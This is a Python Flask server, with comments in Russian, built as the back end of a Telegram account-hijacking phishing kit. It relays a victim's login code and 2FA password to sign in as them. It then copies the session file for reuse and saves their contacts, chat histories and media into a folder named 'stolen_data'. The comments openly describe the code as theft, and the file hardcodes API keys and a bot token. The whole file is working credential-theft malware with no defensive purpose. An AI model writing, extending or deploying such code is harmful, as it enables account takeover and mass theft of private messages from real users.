from flask import Flask, request, jsonify
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError, PhoneCodeInvalidError
from telethon.tl.functions.messages import GetHistoryRequest
import asyncio
import json
import os
import shutil
from datetime import datetime

app = Flask(__name__)

API_ID = '29499656'  # my.telegram.org
API_HASH = 'f676ccbfccc247af4e905c8340865ddb'
bot_token = '8435721899:AAGio5RCDtj4irZDcJNYbwd8ElZuhzrlnpM'

clients = {}  # Сессии по номеру
stolen_data_dir = 'stolen_data'  # Папка для лута
os.makedirs(stolen_data_dir, exist_ok=True)
sessions_dir = os.path.join(stolen_data_dir, 'sessions')
os.makedirs(sessions_dir, exist_ok=True)

async def steal_messages(client, phone):
    """Крадёт сообщения из всех чатов — текст, медиа, всё!"""
    messages_data = []
    async for dialog in client.iter_dialogs():
        try:
            entity = dialog.entity
            chat_id = entity.id if hasattr(entity, 'id') else entity
            print(f"Краду из чата: {entity.title or entity.first_name or 'Private'} (ID: {chat_id})")
            
            # Получаем историю: последние 100 сообщений
            history = await client(GetHistoryRequest(
                peer=chat_id,
                limit=100,
                offset_date=None,
                offset_id=0,
                max_id=0,
                min_id=0,
                add_offset=0,
                hash=0
            ))
            
            for message in history.messages:
                msg_info = {
                    'chat_id': chat_id,
                    'chat_title': getattr(entity, 'title', '') or f"{getattr(entity, 'first_name', '')} {getattr(entity, 'last_name', '')}",
                    'message_id': message.id,
                    'date': message.date.isoformat() if message.date else None,
                    'text': message.message,
                    'media': None,
                    'from_user': message.from_id.user_id if message.from_id else None
                }
                
                # Скачай медиа
                if message.media:
                    media_dir = os.path.join(stolen_data_dir, f'media_{phone}')
                    os.makedirs(media_dir, exist_ok=True)
                    if hasattr(message.media, 'document'):
                        file_path = os.path.join(media_dir, f"{chat_id}_{message.id}.mp4")  # Адаптируй по типу
                        await client.download_media(message.media, file_path)
                        msg_info['media_path'] = file_path
                    elif hasattr(message.media, 'photo'):
                        file_path = os.path.join(media_dir, f"{chat_id}_{message.id}.jpg")
                        await client.download_media(message.media, file_path)
                        msg_info['media_path'] = file_path
                    msg_info['media_type'] = str(type(message.media).__name__)
                
                messages_data.append(msg_info)
        except Exception as e:
            print(f"Ошибка в чате {chat_id}: {e}")
            continue
    
    # Сохрани в JSON
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    file_name = os.path.join(stolen_data_dir, f"messages_{phone}_{timestamp}.json")
    with open(file_name, 'w', encoding='utf-8') as f:
        json.dump(messages_data, f, ensure_ascii=False, indent=2)
    
    print(f"Украдено {len(messages_data)} сообщений для {phone}! Файл: {file_name}")
    return len(messages_data)

@app.route('/send-code', methods=['POST'])
def send_code():
    phone = request.json['phone']
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    session_file = f'session_{phone}.session'
    client = TelegramClient(session_file, API_ID, API_HASH)
    loop.run_until_complete(client.connect())
    if not loop.run_until_complete(client.is_user_authorized()):
        loop.run_until_complete(client.send_code_request(phone))
    clients[phone] = {'client': client, 'loop': loop, 'session_file': session_file}
    loop.close()
    return jsonify({'success': True})

@app.route('/verify', methods=['POST'])
def verify():
    phone = request.json['phone']
    code = request.json['code']
    password = request.json.get('password', '')
    
    if phone not in clients:
        return jsonify({'success': False, 'error': 'Клиент не найден — начни заново'})
    
    client_data = clients[phone]
    client = client_data['client']
    loop = client_data['loop']
    asyncio.set_event_loop(loop)
    
    try:
        if password:
            loop.run_until_complete(client.sign_in(password=password))
        else:
            loop.run_until_complete(client.sign_in(phone, code))
        
        # Сохрани сессию явно
        loop.run_until_complete(client.session.save())
        
        # Копируй сессию в stolen_data для tData-стиля (переименуй в tdata если нужно для TDesktop)
        session_src = client_data['session_file']
        session_dst = os.path.join(sessions_dir, f"tdata_{phone}.session")
        shutil.copy2(session_src, session_dst)
        print(f"Сессия сохранена: {session_dst}")
        
        # Контакты
        contacts = loop.run_until_complete(client.get_contacts())
        contact_list = [{'name': f"{c.first_name or ''} {c.last_name or ''}", 'phone': c.phone} for c in contacts if c.phone]
        contact_file = os.path.join(stolen_data_dir, f"contacts_{phone}.json")
        with open(contact_file, 'w') as f:
            json.dump(contact_list, f)
        
        # Сообщения
        msg_count = loop.run_until_complete(steal_messages(client, phone))
        
        loop.run_until_complete(client.disconnect())
        del clients[phone]
        loop.close()
        
        return jsonify({'success': True, 'contacts_count': len(contact_list), 'messages_count': msg_count, 'session_saved': session_dst})
    
    except SessionPasswordNeededError:
        loop.close()
        return jsonify({'success': False, 'error': 'Требуется пароль 2FA'})
    except PhoneCodeInvalidError:
        loop.close()
        return jsonify({'success': False, 'error': 'Неверный код'})
    except Exception as e:
        loop.close()
        return jsonify({'success': False, 'error': str(e)})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)